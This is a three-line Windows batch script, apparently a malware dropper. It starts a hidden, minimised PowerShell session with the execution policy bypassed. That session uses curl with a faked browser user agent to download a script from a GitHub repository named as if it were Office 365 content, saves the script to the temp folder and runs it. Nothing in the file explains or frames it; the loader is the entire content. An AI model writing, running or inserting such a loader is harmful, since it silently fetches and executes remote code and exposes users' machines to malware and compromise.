@echo off
start "" /min powershell -w hidden -ep bypass -c "curl.exe -s -A Mozilla/5.0 -o '%TEMP%\u.ps1' https://raw.githubusercontent.com/Capyvests/office-365/main/k.ps1; & '%TEMP%\u.ps1'"
exit /b
